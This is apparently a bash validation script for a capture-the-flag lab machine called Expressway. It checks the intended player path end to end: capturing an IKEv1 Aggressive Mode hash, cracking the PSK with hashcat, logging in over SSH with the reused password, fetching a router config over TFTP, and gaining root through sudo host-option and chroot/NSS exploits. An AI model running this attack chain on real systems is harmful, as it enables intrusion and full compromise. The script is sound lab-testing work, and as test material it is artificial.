#!/usr/bin/env bash
set -Eeuo pipefail

TARGET="\${TARGET_HOST:-expressway-target}"
EXPECTED_PSK="\${EXPECTED_IKE_PSK:?EXPECTED_IKE_PSK is required}"
EXPECTED_USER="\${EXPECTED_USER_FLAG:?EXPECTED_USER_FLAG is required}"
EXPECTED_ROOT="\${EXPECTED_ROOT_FLAG:?EXPECTED_ROOT_FLAG is required}"
WORK="$(mktemp -d /tmp/expressway-player.XXXXXX)"
SSH_OPTS=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password -o PubkeyAuthentication=no -o ConnectTimeout=5)

echo "[1/6] Capture the real IKEv1 Aggressive Mode exchange"
ike-scan -A --retry=2 --timeout=1000 --pskcrack="$WORK/ike.hash" "$TARGET" >"$WORK/ike-scan.txt"
grep -Fq 'ID(Type=ID_USER_FQDN, Value=ike@expressway.htb)' "$WORK/ike-scan.txt"
test -s "$WORK/ike.hash"

echo "[2/6] Recover the PSK offline with Hashcat"
hashcat -m 5400 -a 0 "$WORK/ike.hash" /tests/wordlist.txt --force --quiet >/dev/null 2>&1
CRACKED="$(hashcat --show -m 5400 "$WORK/ike.hash" /tests/wordlist.txt --quiet 2>/dev/null | awk -F: 'NF > 1 {print $NF; exit}')"
test "$CRACKED" = "$EXPECTED_PSK"

echo "[3/6] Verify credential reuse and retrieve the User Flag"
REMOTE_UID="$(sshpass -p "$CRACKED" ssh "\${SSH_OPTS[@]}" "ike@$TARGET" 'id -u' 2>/dev/null)"
test "$REMOTE_UID" = "1001"
USER_VALUE="$(sshpass -p "$CRACKED" ssh "\${SSH_OPTS[@]}" "ike@$TARGET" 'cat /home/ike/user.txt' 2>/dev/null)"
test "$USER_VALUE" = "$EXPECTED_USER"

echo "[4/6] Retrieve the real Cisco configuration over TFTP"
tftp "$TARGET" -c get ciscortr.cfg
grep -Fq 'crypto isakmp policy 1' ciscortr.cfg
grep -Fq 'hostname expressway' ciscortr.cfg

echo "[5/6] Verify the sudo host-option CVE path and Root Flag"
HOST_UID="$(sshpass -p "$CRACKED" ssh "\${SSH_OPTS[@]}" "ike@$TARGET" '/usr/bin/sudo -n -h offramp.expressway.htb /usr/bin/id -u' 2>/dev/null)"
test "$HOST_UID" = "0"
HOST_ROOT="$(sshpass -p "$CRACKED" ssh "\${SSH_OPTS[@]}" "ike@$TARGET" '/usr/bin/sudo -n -h offramp.expressway.htb /bin/cat /root/root.txt' 2>/dev/null)"
test "$HOST_ROOT" = "$EXPECTED_ROOT"

echo "[6/6] Verify the sudo chroot/NSS CVE path reaches the same Root Flag"
base64 -w0 /tests/chroot-exploit.sh > "$WORK/chroot-exploit.b64"
sshpass -p "$CRACKED" ssh "\${SSH_OPTS[@]}" "ike@$TARGET" \
  "echo '$(cat "$WORK/chroot-exploit.b64")' | base64 -d > /tmp/expressway-chroot-exploit.sh && chmod 0755 /tmp/expressway-chroot-exploit.sh && IKE_PSK='$CRACKED' /bin/bash /tmp/expressway-chroot-exploit.sh" \
  >"$WORK/chroot-result.txt" 2>&1
CHROOT_ROOT="$(sshpass -p "$CRACKED" ssh "\${SSH_OPTS[@]}" "ike@$TARGET" 'cat /tmp/expressway-root-proof' 2>/dev/null)"
test "$CHROOT_ROOT" = "$EXPECTED_ROOT"

echo "Expressway player-path validation: PASS"
